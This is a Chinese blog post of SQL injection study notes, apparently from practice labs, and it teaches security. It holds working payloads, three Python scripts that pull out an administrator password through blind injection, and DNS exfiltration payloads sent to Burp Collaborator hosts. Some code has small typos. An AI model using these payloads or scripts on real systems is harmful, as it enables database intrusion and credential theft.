---
title: SQL注入基本知识（不定时更新）
author: hsjcha
blog_name: HSJCHA LAB
blog_url: https://hsjcha-lab.xyz/
source_url: https://hsjcha-lab.xyz/2026/04/30/sql-injection-basics-ongoing
published_at: '2026-04-30'
archived_at: '2027-01-02'
category: 01-web-security
tags:
- Hexo Theme Keep
summary: 整理了一下 SQL 注入的基础笔记，覆盖注释绕过、UNION 查询、盲注、报错注入、时间盲注、OAST 外带与防御思路。
license: 版权归原作者所有
content_hash: sha256:7a4dfc23801b58b0ad11582309c7a528f4db71646909cbdb0c73f62762b20c49
---

> **原文标题**：SQL注入基本知识（不定时更新）
> **作者 / 博客**：hsjcha（[HSJCHA LAB](https://hsjcha-lab.xyz/)）
> **原文链接**：<https://hsjcha-lab.xyz/2026/04/30/sql-injection-basics-ongoing>
> **发布日期**：2026-04-30 ｜ **归档日期**：2027-01-02
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

整理了一下 SQL 注入的基础笔记，覆盖注释绕过、UNION 查询、盲注、报错注入、时间盲注、OAST 外带与防御思路。

## 基本知识

当你点击一个网站的分类页面，浏览器会请求类似与以下URL：

```sql
https://insecure-website.com/products?category=Gifts
```

而后台数据库会发出SQL查询

```sql
SELECT * FROM products WHERE category = 'Gifts' AND released = 1
```

这里的released = 1, 代表着只能看已发布的产品

假设网站没有针对SQL注入攻击的防御措施，就可以通过 ‘-- 来显示所有产品

```sql
SELECT * FROM products WHERE category = 'Gifts'--' AND released = 1
```

在SQL语句中 -- 生注释指示符，这意味着 ‘Gifts’--‘ 后面的内容会被注释掉，来达到显示所有产品的目的

也可以通过 ‘OR+1=1-- 来达到相同的目的

```sql
https://insecure-website.com/products?category=Gifts'+OR+1=1--
```

```sql
SELECT * FROM products WHERE category = 'Gifts' OR 1=1--' AND released = 1
```

这里的查询会返回 分类为Gifts 或 1=1 的所有项目，但是因1=1 始终为真，所以查询所有项目

### --注释的应用

注释 : 用注释来截断查询

```sql
Oracle           --comment
Microsoft        --comment
                 /*comment*/
PostgreSQL       --comment
                 /*comment*/
MySQL            #comment
                 -- comment
                 /*comment*/
```

当一个网站需要用户密码来登录时，SQL会通过查询来验证有没有这个用户，成功则登录

```sql
SELECT * FROM users WHERE username = 'hsjcha' AND password = '123456'
```

但是可以通过 -- 注释掉WHERE字句中的密码查询部分，来进行管理员登录

```sql
username=admin'--&password=123456   //密码顺便填，来保证不为空

SELECT * FROM users WHERE username = 'admin'--' AND password = '123456'
```

## 从数据库表中检索数据

当程序存在SQL注入漏洞，可以通过 UNION 来检索其他表的数据，并且把结果附加到原始查询

要 UNION 正常工作有两个关键要求：

- 各个查询返回相同数量的列
- 各个查询每一列的数据类型需兼容

确定几列
方法1：’ ORDER BY 1-- //这个数字可以从大到小，直到不发生错误
方法2：’ UNION SELECT NULL,NULL-- //空值的数量根据情况添加，直到发生错误

```sql
方法1
/filter?category=Gifts'+ORDER+BY+3--
测试在 ' ORDER BY 4 会报错，那就是有3列

方法2
/filter?category=Gifts'UNION+SELECT+NULL,NULL,NULL--
```

寻找可用的数据类型的列

一般需要的数据都是字符串形式，所以需要找到数据类型是字符串或者字符串数据兼容的，可以通过 UNION SELECT 有效负载来为每列放置字符串值，如果没有报错且返回包括注入字符串在内的额外内容，那就找对了

```sql
/filter?category=Gifts'+UNION+SELECT+'hsjcha',NULL,NULL--
/filter?category=Gifts'+UNION+SELECT+NULL,'hsjcha',NULL--
/filter?category=Gifts'+UNION+SELECT+NULL,NULL,'hsjcha'-- //正常返回
```

使用SQL 注入 UNION 攻击来检索有趣的数据

当确定列数，且找到哪些列可以存储字符串数据，就可以检索数据了

题目提示数据库有一个’user’表，有两列：’username’ 和 ‘password’

```sql
/filter?category=Gifts'+ORDER+BY+2--
/filter?category=Gifts'+UNION+SELECT+'hsj','cha'--
/filter?category=Gifts'+UNION+SELECT+username,+password+FROM+users--
```

返回 账号密码
administrator
fvpt9j5afl6kkwjp64g6

### 检查数据库

为了利用 SQL 注入漏洞，通常要找数据库相关信息

- 数据库软件类型和版本
- 数据库的表和列

查询数据库版本

> Tip: Oracle 有一个内置表 `dual`

```sql
Oracle        SELECT BANNER FROM v$version
              SELECT version FROM v$instance
Microsoft     SELECT @@version
MySQL         SELECT @@version
PostgreSQL    SELECT version()
```

#### Oracle

```sql
先确定列数和可用列，在查找数据库信息
/filter?category=Gifts'+UNION+SELECT+'hsj','cha'+FROM+dual--
/filter?category=Gifts'+UNION+SELECT+BANNER,+NULL+FROM+v$version--
```

#### MySQL / Microsoft

```sql
先确定列数和可用列，在查找数据库信息
/filter?category=Gifts'+UNION+SELECT+'hsj','cha'#
/filter?category=Gifts'+UNION+SELECT+@@version,+NULL#
```

### 列出数据库内容

多数的数据库都有一组信息模式的视图（Oracle 除外）

查表查列

```sql
Oracle      SELECT * FROM all_tables
            SELECT * FROM all_tab_columns WHERE table_name = 'xxx'

Microsoft   SELECT * FROM information_schema.tables
            SELECT * FROM information_schema.columns WHERE table_name = 'xxx'

PostgreSQL  SELECT * FROM information_schema.tables
            SELECT * FROM information_schema.columns WHERE table_name = 'xxx'

MySQL       SELECT * FROM information_schema.tables
            SELECT * FROM information_schema.columns WHERE table_name = 'xxx'
```

#### MySQL / Microsoft

```sql
查列数
' UNION SELECT 'hsj','cha'--   //2列
查表
' UNION SELECT table_name, NULL FROM information_schema.tables--   //users_xlansl
查列
' UNION SELECT column_name, NULL FROM information_schema.columns WHERE table_name='users_xlansl'--  //username_slrexo，password_ytmiud
获取账号密码
' UNION SELECT username_slrexo, password_ytmiud FROM users_xlansl--

administrator
45bshha9khaz8pqy3nd8
```

> Tip: 在burp suite 可以先把SQL注入词写好再通过 ctrl + u 来url加密

#### Oracle

```sql
查列数
' UNION SELECT 'hsj', 'cha' FROM dual--
查表
' UNION SELECT table_name, NULL FROM all_tables--   //USERS_UGYJZG
查列
' UNION SELECT column_name, NULL FROM all_tab_columns WHERE table_name='USERS_UGYJZG'--  //USERNAME_OWQTBT, PASSWORD_EXCGYW
获取账号密码
' UNION SELECT USERNAME_OWQTBT, PASSWORD_EXCGYW FROM USERS_UGYJZG--

administrator
cn8sz9drqsc8tcrw0a8f
```

### 在单一列中查询多个值

当数据库只有一个列可以显示字符串的值，就可以用 ‘||’ 把两个结果串起来一起输出

字符串连接:把多条字符串连接起来，形成一个

```sql
Oracle      'cyber'||'security'
Microsoft   'cyber'+'security'
PostgreSQL  'cyber'||'security'
MySQL      CONCAT('cyber','security')
```

```sql
查列
' UNION SELECT NULL, 'cha'--
查表
' UNION SELECT NULL, table_name FROM information_schema.tables--  //users
查列
' UNION SELECT NULL, column_name FROM information_schema.columns WHERE table_name='users'--  //username, password
通过字符串连接将账号密码串起来
' UNION SELECT NULL, username||'~'||password FROM users--

返回结果：
wiener~ysqrt4zj7g71btq1khij
administrator~76cjhfd73x8k3quk1nya
```

## SQL 盲注

使用场景：当http响应不返回SQL查询结果或者数据库错误消息

### 带条件响应的SQL盲注

假设一个程序使用包含cookie值的SQL查询，查询结果不会返回，有不显示错误，但是如果查询成功会返回欢迎回归

```sql
Cookie: TrackingId=7X57izWwJTjiQlOJ' AND '1'='1;   //welcome back
Cookie: TrackingId=7X57izWwJTjiQlOJ' AND '1'='2;   //无返回显示
```

子串：从指定偏移和指定长度提取字符串的一部分

```sql
下面返回的都是ba
Oracle      SUBSTR('foobar', 4, 2)
Microsoft   SUBSTRING('foobar', 4, 2)
PostgreSQL  SUBSTRING('foobar', 4, 2)
MySQL       SUBSTRING('foobar', 4, 2)
```

### 布尔盲注

通过数据库返回的报错来推断条件为真

```sql
Oracle      SELECT CASE WHEN (YOUR-CONDITION-HERE) THEN TO_CHAR(1/0) ELSE NULL END FROM dual
Microsoft   SELECT CASE WHEN (YOUR-CONDITION-HERE) THEN 1/0 ELSE NULL END
PostgreSQL  1 = (SELECT CASE WHEN (YOUR-CONDITION-HERE) THEN 1/(SELECT 0) ELSE NULL END)
MySQL       SELECT IF(YOUR-CONDITION-HERE,(SELECT table_name FROM information_schema.tables),'a')
```

> Hint: 包含一个users 表， 列为 username 和 password

```sql
确认是否存在user 表
'AND (SELECT 'a' FROM users LIMIT 1)='a  //welcome bakc

确认是否存在一个administrator 用户
' AND (SELECT 'a' FROM users WHERE username='administrator')='a

确认administrator 密码的字符数
' AND (SELECT 'a' FROM users WHERE username='administrator' AND LENGTH(password)>19)='a  //大于19 但不大于20
' AND (SELECT 'a' FROM users WHERE username='administrator' AND LENGTH(password)=20)='a  //有20位字符

爆真值
// 先选择intruder 模式， Sniper attack
' AND (SELECT SUBSTRING(password,1,1) FROM users WHERE username='administrator')='$a$
// 选择brute force 暴力破解模式： 值 = a-z, 0-9
// 再加一个GREP-MATCH 匹配 填Welcome back, 就可以开始爆破了

第二位返回结果：i

现在爆第二位, 把子串换成 SUBSTRING(password,2,1)
' AND (SELECT SUBSTRING(password,2,1) FROM users WHERE username='administrator')='$a$
第二位返回结果:6
第三位返回结果:r
......
最终结果：i6r1hvc5lf3ggz7vwde5
```

但是burpsuite有个坏处就是要每一位爆完都要重新改，所以这里推荐用脚本，也可以自己手注一遍，来了解原理

这里我用的是多线程二分查找，所以速度会快很多

```python
import requests  # 导入用于发送网络请求的库
import concurrent.futures  # 导入用于实现多线程并发执行的库

# --- 基础配置 (需根据浏览器获取的最新的 TrackingId 和 session 进行修改) ---
URL = "https://xxxxxx/"
SESSION = "xxxx"                   # 用户当前的会话 Cookie
TRACKING_ID = "xxxxx"              # 原始的 TrackingId，我们将在此处拼接注入语句
SUCCESS_MARKER = "Welcome back"    # 页面返回该字符串代表 SQL 语句执行结果为 "真"

PASSWORD_LENGTH = 20  # 目标 administrator 密码的固定长度
results = {}          # 创建全局字典，用于存放各线程破解出的字符（键为位置，值为字符）

def crack_position(pos):
    """
    该函数负责利用二分查找算法破解密码中特定位置 (pos) 的单个字符
    """
    low = 32   # ASCII 可打印字符范围的起始值 (空格)
    high = 126  # ASCII 可打印字符范围的结束值 (~)

    while low <= high:  # 当搜索区间还未重合时持续查找
        mid = (low + high) // 2  # 取当前范围的中点

        # 构造 SQL 注入 Payload：判断第 pos 位字符的 ASCII 码是否大于 mid
        # SUBSTRING(password,{pos},1) 取第 pos 位字符；ASCII() 将其转为数字
        payload = f"{TRACKING_ID}' AND (SELECT ASCII(SUBSTRING(password,{pos},1)) FROM users WHERE username='administrator')>{mid}--"

        cookies = {"TrackingId": payload, "session": SESSION}  # 将 Payload 放入 Cookie 中发送

        try:
            resp = requests.get(URL, cookies=cookies, timeout=10)  # 发送 GET 请求，设置 10 秒超时
            if SUCCESS_MARKER in resp.text:
                # 如果响应中包含 "Welcome back"，说明判断为真，目标字符在 mid 的右侧
                low = mid + 1
            else:
                # 如果判断为假，说明目标字符小于或等于 mid，目标在左侧
                high = mid - 1
        except Exception as e:
            return f"Error at pos {pos}: {e}"  # 捕获网络异常

    # 二分查找收敛后，low 对应的值即为该位置字符的 ASCII 码
    char = chr(low)
    print(f"[+] 位置 {pos:02d} 破解成功: {char}")  # 实时打印破解进度
    return pos, char  # 返回位置索引和对应的字符

def run_multithreaded():
    """
    多线程管理函数：同时开启多个线程进行破解，极大提升效率
    """
    print(f"[!] 启动多线程破解 (最大并行线程数: {PASSWORD_LENGTH})...")

    # 使用 ThreadPoolExecutor 创建线程池
    with concurrent.futures.ThreadPoolExecutor(max_workers=PASSWORD_LENGTH) as executor:
        # 提交 20 个任务（每个任务负责破解密码的一位），生成 future 对象字典
        future_to_pos = {executor.submit(crack_position, i): i for i in range(1, PASSWORD_LENGTH + 1)}

        # 按照线程完成的先后顺序获取结果
        for future in concurrent.futures.as_completed(future_to_pos):
            pos, char = future.result()  # 获取 crack_position 返回的 pos 和 char
            results[pos] = char          # 将结果存入字典，以便后续按正确顺序排序

    # 根据位置索引 (1-20) 从字典提取字符，拼接成完整的最终密码
    final_password = "".join([results[i] for i in range(1, PASSWORD_LENGTH + 1)])
    print("\n" + "="*40)
    print(f"[*] 破解完成！administrator 最终密码为: {final_password}")
    print("="*40)

if __name__ == "__main__":
    run_multithreaded()  # 脚本运行入口
```

### 报错注入

当查询不返回任何响应时，可以通过在条件为真时，故意造成错误，来判断真实性

```sql
Microsoft    SELECT 'foo' WHERE 1 = (SELECT 'secret')
PostgreSQL   SELECT CAST((SELECT password FROM users LIMIT 1) AS int)
MySQL        SELECT 'foo' WHERE 1=1 AND EXTRACTVALUE(1, CONCAT(0x5c, (SELECT 'secret')))
```

```sql
确定数据库类型
'||(SELECT '')||              //state: 500
'||(SELECT '' FROM dual)||    //state: 200 确认是Oracle

确认是否存在users表且含有至少一行数据
'||(SELECT '' FROM users WHERE ROWNUM = 1)||'  // 200 ok

测试条件
'||(SELECT CASE WHEN (1=1) THEN TO_CHAR(1/0) ELSE '' END FROM dual)||'   // 500
'||(SELECT CASE WHEN (1=2) THEN TO_CHAR(1/0) ELSE '' END FROM dual)||'   // 200
这里说明可以利用当条件为真，来返回报错

查询是否存在administrator
'||(SELECE CASE WHEN (1=1) THEN TO_CHAR(1/0) ELSE '' END FROM users WHERE username='administrator')||'  //500

确认管理员密码字符数
'||(SELECT CASE WHEN LENGHT(password)>20 THEN TO_CHAR(1/0) ELSE '' END FROM users WHERE username='administrator')||'  //200
'||(SELECT CASE WHEN LENGTH(password)=20 THEN TO_CHAR(1/0) ELSE '' END FROM users WHERE username='administrator')||'  //500

爆破密码
'||(SELECT CASE WHEN SUBSTR(password,1,1)='$a$' THEN TO_CHAR(1/0) ELSE '' END FROM users WHERE username='administrator')||'
第1位：3
'||(SELECT CASE WHEN SUBSTR(password,2,1)='§a§' THEN TO_CHAR(1/0) ELSE '' END FROM users WHERE username='administrator')||'
第2位：0
....
最终结果：3o764sluuy1iiilf8l2v
```

多线程二分查找脚本

```python
import httpx  # 导入支持异步和 HTTP/2 的网络库，用于发送 HTTP 请求
import asyncio # 导入异步 I/O 库，用于管理并发任务

# --- 配置区：根据你的实验环境修改这些值 ---
# 目标 Lab 的基础 URL
TARGET_URL = "https://xxxxx/"
# 你的登录 Session 追踪 Cookie
SESSION_COOKIE = "xxxxx"
# 注入点 TrackingId 的固定前缀
TRACKING_ID_BASE = "xxxxx"
# 预期的密码长度，通常为 20 位
PASSWORD_LENGTH = 20

# --- 核心逻辑函数 ---

async def is_ascii_greater_than(client, pos, value):
    """
    判断逻辑函数：通过报错判断第 pos 位的字符 ASCII 码是否大于给定的 value。
    """
    # 构造 Payload：
    # 1. 使用 SUBSTR 截取第 pos 位字符
    # 2. 使用 ASCII 将其转为数值
    # 3. 使用 CASE WHEN 判断是否大于 value
    # 4. 如果为真，执行 TO_CHAR(1/0) 导致数据库报错（返回 HTTP 500）
    payload = f"'||(SELECT CASE WHEN ASCII(SUBSTR(password,{pos},1))>{value} THEN TO_CHAR(1/0) ELSE '' END FROM users WHERE username='administrator')||'"

    # 构造请求所需的 Cookies 字典
    cookies = {
        "TrackingId": f"{TRACKING_ID_BASE}{payload}",
        "session": SESSION_COOKIE
    }

    try:
        # 发送异步异步 GET 请求
        # timeout=10.0 防止网络卡死；follow_redirects=False 提高速度（我们只需要状态码）
        resp = await client.get(TARGET_URL, cookies=cookies, timeout=10.0, follow_redirects=False)

        # 如果服务器返回 500，说明 SQL 里的 CASE 逻辑成立（即 ASCII 值大于 value）
        return resp.status_code == 500
    except Exception:
        # 如果发生连接错误或超时，返回 False
        return False

async def find_char(client, pos):
    """
    二分查找函数：负责确定密码中某一个位置（pos）的字符。
    """
    low = 32   # ASCII 可打印字符的起始值（空格）
    high = 126 # ASCII 可打印字符的结束值（~号）
    result_char = "?" # 初始化占位符

    # 标准二分查找循环
    while low <= high:
        mid = (low + high) // 2 # 取中间值
        # 询问服务器：该位置字符的 ASCII 码是否大于中间值？
        if await is_ascii_greater_than(client, pos, mid):
            # 如果大于，说明字符在右半部分，调高下限
            low = mid + 1
            result_char = chr(low) # 更新当前推测的字符
        else:
            # 如果不大于，说明字符在左半部分或就是当前值，调低上限
            high = mid - 1
            result_char = chr(low) # 更新当前推测的字符

    # 打印当前位置的查找进度
    print(f"[+] Position {pos} determined: {result_char}")
    return pos, result_char # 返回位置索引和最终确定的字符

async def main():
    """
    主程序入口：管理并发任务和汇总结果。
    """
    # 配置连接池限制：同时最多保持 10 个长连接，最大并发请求数为 20
    limits = httpx.Limits(max_keepalive_connections=10, max_connections=20)

    # 创建异步客户端上下文
    # http2=True 启用 HTTP/2 协议提高并发效率；verify=False 忽略 SSL 证书检查（实验环境常用）
    async with httpx.AsyncClient(http2=True, limits=limits, verify=False) as client:

        # 列表推导式：为密码的每一个位置创建一个 find_char 协程任务
        # 这 20 个任务会被几乎同时提交，而不是一个接一个排队
        tasks = [find_char(client, i) for i in range(1, PASSWORD_LENGTH + 1)]

        print(f"[*] Starting concurrent Binary Search for {PASSWORD_LENGTH} characters...")

        # 使用 asyncio.gather 并行执行所有任务，并等待它们全部返回结果
        results = await asyncio.gather(*tasks)

        # 整理结果：gather 返回的顺序不一定固定，所以按 pos 位置排序
        results.sort()

        # 提取排序后的字符，拼接成完整的字符串
        password = "".join([char for pos, char in results])

        # 打印最终爆破出的密码
        print(f"\n[!] Full Password: {password}")

if __name__ == "__main__":
    # 启动异步事件循环执行 main 函数
    asyncio.run(main())
```

### 基于错误消息的SQL注入数据提取

就是在注入时，会提示错误消息，可以使查询更容易

CAST() 函数： 允许将一种数据类型转成另一种，来引起报错 （字符限制也能用）

```sql
CAST((SELECT example_column FROM example_table) AS int)

如果我读取的数据是一个字符串，通过CAST 强制转整数可能会引起错误
ERROR: invalid input syntax for type integer: "Example data"
```

```sql
看看报错消息
TrackingId=5JmyJDuefpri5ybX'
Unterminated string literal started at position 52 in SQL SELECT * FROM tracking WHERE id = '5JmyJDuefpri5ybX''. Expected  char
//有一个未闭合的单引号

确认闭合
'--  //200

尝试转数据类型来获取报错消息
' AND CAST((SELECT 1) AS INT)--  //提示需要布尔表达式
' AND 1=CAST((SELECT 1) AS INT)--  //200

查用户名
TrackingId=5JmyJDuefpri5ybX' AND 1=CAST((SELECT username FROM users) AS INT)--
//由于字符限制，查询被截断了， 这里可以把cookie 的原始值删了，来增加空间

TrackingId=' AND 1=CAST((SELECT username FROM users) AS INT)--;
//还是返回错误了，因为返回了多行数据，修改一下，只返回一行

TrackingId=' AND 1=CAST((SELECT username FROM users LIMIT 1) AS INT)--;
ERROR: invalid input syntax for type integer: "administrator"
//泄露了一个用户名 'administrator'

利用报错消息还泄露密码
TrackingId=' AND 1=CAST((SELECT password FROM users LIMIT 1) AS INT)--
//ERROR: invalid input syntax for type integer: "n7qltqe59y4zl9ucynpe"

administrator
n7qltqe59y4zl9ucynpe
```

### 时间盲注

如果数据库在查询中发生错误并且处理掉，那将它的响应就没有任何区别。在这种情况下可以通过注入条件为真，来触发时间延迟

比如在Microsoft SQL server 可通过下面的来触发时间延迟

```sql
'; IF (1=2) WAITFOR DELAY '0:0:10'--
// 1=2 条件为假，不触发

'; IF (1=1) WAITFOR DELAY '0:0:10'--
// 1=1 条件为真，触发10秒延迟
```

其他数据库类型的写法

```sql
Oracle       SELECT CASE WHEN (YOUR-CONDITION-HERE) THEN 'a'||dbms_pipe.receive_message(('a'),10) ELSE NULL END FROM dual
Microsoft    IF (YOUR-CONDITION-HERE) WAITFOR DELAY '0:0:10'
PostgreSQL   SELECT CASE WHEN (YOUR-CONDITION-HERE) THEN pg_sleep(10) ELSE pg_sleep(0) END
MySQL        SELECT IF(YOUR-CONDITION-HERE,SLEEP(10),'a')
```

#### PostgreSQL

```sql
测试是否延迟
TrackingId=IgW6A4NSM0ymuFE5'%3bSELECT+CASE+WHEN+(1%3d1)+THEN+pg_sleep(5)+ELSE+pg_sleep(0)+END--;
//要自己url加密才能过，用明文不行

确认是否存在adminstrator
x'%3bSELECT+CASE+WHEN+(username%3d'administrator')+THEN+pg_sleep(5)+ELSE+pg_sleep(0)+END+FROM+users--

测试administrator密码有多少字符
x'%3bSELECT+CASE+WHEN+(username%3d'administrator'+AND+LENGTH(password)=20)+THEN+pg_sleep(5)+ELSE+pg_sleep(0)+END+FROM+users--

爆密码
x'%3bSELECT+CASE+WHEN+(username%3d'administrator'+AND+SUBSTRING(password,1,1)='a')+THEN+pg_sleep(5)+ELSE+pg_sleep(0)+END+FROM+users--
//这里主要看响应时间最长的
第1位：0

x'%3bSELECT+CASE+WHEN+(username%3d'administrator'+AND+SUBSTRING(password,2,1)='a')+THEN+pg_sleep(5)+ELSE+pg_sleep(0)+END+FROM+users--
第2位：k
....
最终密码:0k67ziygusvbca4xw9c7
```

串行二分查找脚本，这里不推荐使用多线程

```python
import httpx  # 导入 httpx 库，用于发送异步 HTTP 请求
import asyncio # 导入 asyncio，用于管理异步事件循环和任务切换
import time    # 导入 time 库，用于精确计算请求耗时
from urllib.parse import quote # 从 urllib 导入 quote，用于对 SQL Payload 进行 URL 编码

# --- 配置区 ---
# 实验环境的目标 URL
TARGET_URL = "https://xxxxx/"
# 维持登录状态或实验进度的 Session Cookie
SESSION_COOKIE = "xxxxx"
# 注入点 TrackingId 的初始前缀值（根据抓包结果设置）
TRACKING_ID_BASE = "xxxxx"
# 目标密码的长度，实验通常固定为 20 位
PASSWORD_LENGTH = 20
# 触发数据库延时的秒数（pg_sleep 的参数）
SLEEP_TIME = 3
# 耗时判断阈值：如果请求返回时间超过 2.5s，我们就认为 SQL 语句中的 pg_sleep 被执行了
THRESHOLD = 2.5

# --- 核心判断逻辑 ---

async def check_condition(client, pos, mid):
    """
    核心逻辑：通过时间延迟判断第 pos 位字符的 ASCII 码是否大于 mid。
    """
    # 构造原始 SQL Payload：
    # 逻辑：截取 password 第 pos 位转为 ASCII，若大于 mid，则让数据库睡眠 SLEEP_TIME 秒，否则睡眠 0 秒。
    raw_payload = f"';SELECT CASE WHEN (username='administrator' AND ASCII(SUBSTRING(password,{pos},1))>{mid}) THEN pg_sleep({SLEEP_TIME}) ELSE pg_sleep(0) END FROM users--"

    # 对 Payload 进行 URL 编码，将特殊字符（如 ; ' ( )）转换为服务器能识别的 %xx 格式
    encoded_payload = quote(raw_payload)

    # 构造包含注入 Payload 的 Cookies 字典
    cookies = {
        "TrackingId": f"{TRACKING_ID_BASE}{encoded_payload}",
        "session": SESSION_COOKIE
    }

    # 记录请求发送前的时间戳
    start = time.time()
    try:
        # 发送异步 GET 请求。timeout 设置为 20s 是为了确保能等完 pg_sleep 的延时
        await client.get(TARGET_URL, cookies=cookies, timeout=20.0)
        # 计算请求返回所消耗的总时间
        duration = time.time() - start

        # 如果耗时大于等于阈值，返回 True（代表判断条件成立），否则返回 False
        return duration >= THRESHOLD
    except Exception as e:
        # 捕获网络异常（如超时、断网等），防止脚本中断
        print(f"\n[!] Request error: {e}")
        return False

async def find_char_serially(client, pos):
    """
    二分查找算法实现：在 ASCII 32 到 126 范围内查找第 pos 位的准确字符。
    """
    low = 32   # 二分查找下限：ASCII 可打印字符起始值（空格）
    high = 126 # 二分查找上限：ASCII 可打印字符结束值（~）

    while low <= high:
        # 当 low 追上 high 时，说明查找范围已缩小到唯一确定的点
        if low == high:
            return chr(low)

        # 取中间值进行探测
        mid = (low + high) // 2

        # 调用判断函数：询问“该位置字符 ASCII 是否大于中间值？”
        if await check_condition(client, pos, mid):
            # 如果大于，说明目标字符在右侧区间，更新下限
            low = mid + 1
        else:
            # 如果不大于，说明目标字符就在左侧区间（含 mid 本身），更新上限
            high = mid

        # 每一轮二分判断后强制微休 0.1s，缓解服务器压力，防止因连续请求导致的误报
        await asyncio.sleep(0.1)

    # 循环结束，返回最终确定的字符
    return chr(low)

async def main():
    """
    主控制流：配置客户端并启动循环探测。
    """
    # 限制连接池：max_connections=1 强制所有请求串行发送，这是时间盲注最稳妥的做法
    limits = httpx.Limits(max_keepalive_connections=1, max_connections=1)

    # 初始化异步客户端，开启 HTTP/2 支持，忽略 SSL 验证（verify=False）
    async with httpx.AsyncClient(http2=True, limits=limits, verify=False) as client:
        print(f"[*] Starting Stable Serial Binary Search...")
        print(f"[*] Password Length: {PASSWORD_LENGTH}")

        password = "" # 用于存放最终拼接出的密码字符串

        # 外层循环：根据设定的长度，一位一位地破解
        for i in range(1, PASSWORD_LENGTH + 1):
            # 实时更新控制台当前位置信息，\r 表示不换行回到行首
            print(f"[*] Cracking position {i}...", end="\r")

            # 调用二分查找函数获取该位置字符
            char = await find_char_serially(client, i)
            # 将新找到的字符拼接到结果中
            password += char

            # 打印当前已破解出来的部分密码
            print(f"[+] Position {i}: {char} | Current password: {password}")

        # 所有位置破解完成，输出最终结果
        print(f"\n\n[!] Success! Final Password: {password}")

if __name__ == "__main__":
    # 使用 asyncio 运行 main 协程，进入异步执行环境
    asyncio.run(main())
```

### OAST 外带盲注

当程序使用异步执行，用多条线程来执行任务时，上面的所有注入均无响应。在这种情况下可以利用外带网络交互来注入，且返回数据。（通常使用DNS）

> 这里需要用到burp suite 专业版的 collaborator

DNS 查询：让数据库对外部域名DNS查询 ，主要查询是否能外带，且存不存在漏洞

```sql
Oracle
  适用于XXE漏洞             SELECT EXTRACTVALUE(xmltype('<?xml version="1.0" encoding="UTF-8"?><!DOCTYPE root [ <!ENTITY % remote SYSTEM "http://BURP-COLLABORATOR-SUBDOMAIN/"> %remote;]>'),'/l') FROM dual
  进行补漏洞丁了就用这个     SELECT UTL_INADDR.get_host_address('BURP-COLLABORATOR-SUBDOMAIN')

Microsoft     exec master..xp_dirtree '//BURP-COLLABORATOR-SUBDOMAIN/a'
PostgreSQL    copy (SELECT '') to program 'nslookup BURP-COLLABORATOR-SUBDOMAIN'
Mysql         LOAD_FILE('\\\\BURP-COLLABORATOR-SUBDOMAIN\\a')
              SELECT ... INTO OUTFILE '\\\\BURP-COLLABORATOR-SUBDOMAIN\a'
```

```sql
Oracle XXE漏洞的示范
'+UNION+SELECT+EXTRACTVALUE(xmltype('<%3fxml+version%3d"1.0"+encoding%3d"UTF-8"%3f><!DOCTYPE+root+[+<!ENTITY+%25+remote+SYSTEM+"http%3a//6ahl81dqakatni3g0mrzuu9rnit9hz5o.oastify.com/">+%25remote%3b]>'),'/l')+FROM+dual--

返回内容：
     The Collaborator server received a DNS lookup of type AAAA for the domain name
     v7kmkpg1rb348mvm8vqb.tli8joodl7lgy5e3b92m5hkey54wsngc.oastify.com.
     The lookup was received from IP address 34.245.205.119:14384 at 2026-abr.-29      07:27:29.265 UTC.
```

DNS 数据外泄：让数据库对包含注入查询结果的外部域名进行DNS查询，返回数据

```sql
Oracle        SELECT EXTRACTVALUE(xmltype('<?xml version="1.0" encoding="UTF-8"?><!DOCTYPE root [ <!ENTITY % remote SYSTEM "http://'||(SELECT YOUR-QUERY-HERE)||'.BURP-COLLABORATOR-SUBDOMAIN/"> %remote;]>'),'/l') FROM dual
Microsoft     declare @p varchar(1024);set @p=(SELECT YOUR-QUERY-HERE);exec('master..xp_dirtree "//'+@p+'.BURP-COLLABORATOR-SUBDOMAIN/a"')
MySQL         SELECT YOUR-QUERY-HERE INTO OUTFILE '\\\\BURP-COLLABORATOR-SUBDOMAIN\a'

PostgreSQL    权限控制和语法限制比较严格所以要用下面的方法来操作

-- 1. 创建或替换一个名为 f 的函数
create OR replace function f() returns void as $$

-- 2. 声明变量：c 用于存最终命令，p 用于存查出来的密码
declare c text;
declare p text;

begin
  -- 3. 执行你的查询（比如查密码），并把结果存入变量 p
  SELECT into p (SELECT password FROM users LIMIT 1);

  -- 4. 拼接成 shell 命令：nslookup 密码.你的域名
  c := 'copy (SELECT '''') to program ''nslookup '||p||'.BURP-COLLABORATOR-SUBDOMAIN''';

  -- 5. 执行这个动态拼接出来的命令
  execute c;
END;

-- 6. 核心：指定编程语言为 plpgsql，并声明“以创建者权限运行”
$$ language plpgsql security definer;

-- 7. 最后：调用这个函数触发攻击
SELECT f();
```

```sql
Oracle XXE漏洞的示范
'+UNION+SELECT+EXTRACTVALUE(xmltype('<%3fxml+version%3d"1.0"+encoding%3d"UTF-8"%3f><!DOCTYPE+root+[+<!ENTITY+%25+remote+SYSTEM+"http%3a//'||(SELECT+password+FROM+users+WHERE+username%3d'administrator')||'.tli8joodl7lgy5e3b92m5hkey54wsngc.oastify.com/">+%25remote%3b]>'),'/l')+FROM+dual--

//返回内容：v7kmkpg1rb348mvm8vqb.tli8joodl7lgy5e3b92m5hkey54wsngc.oastify.com.
密码：v7kmkpg1rb348mvm8vqb
```

### 堆叠查询注入

批量执行多个查询，但只返回第一个结果。一般通过第二次查询触发 DNS 查询、条件错误或时间延迟

```sql
Oracle       不支持
Microsoft    QUERY-1-HERE; QUERY-2-HERE
             QUERY-1-HERE QUERY-2-HERE
PostgreSQL   QUERY-1-HERE; QUERY-2-HERE
MySQL        QUERY-1-HERE; QUERY-2-HERE  //通常不支持
```

## 存储型SQL 注入

普通的SQL注入主要发生在程序处理HTTP请求的输入，并以不安全的方式把输入整合到SQL查询中。而存储型就是先把用户输入存储起来，等待后面的某一次HTTP请求这个存储的数据，并以不安全的方式整合到SQL查询中。

## 绕过技巧

客户端和服务器都使用多种不同的编码在系统间传递数据，当要使用数据时就会先解码

- 服务器 - URL 解码
- 客户端 - HTML解码

常见的混淆，以下的编码都可以套娃，但是一般的题目不会这么恶心

| 编码名称 | 例子 1 (admin) | 例子 2 (password) |
| --- | --- | --- |
| `URL 编码` | `admin` | `password` |
| `双重 URL 编码` | `%2561%2564%256d%2569%256e` | `%2570%2561%2573%2573%2577%256f%2572%2564` |
| `UTF-8` | `%c0%a1%c0%a4%c0%ad%c0%a9%c0%ae` | `%c1%b0%c0%a1%c1%b3%c1%b3%c1%b7%c0%af%c1%b2%c0%a4` |
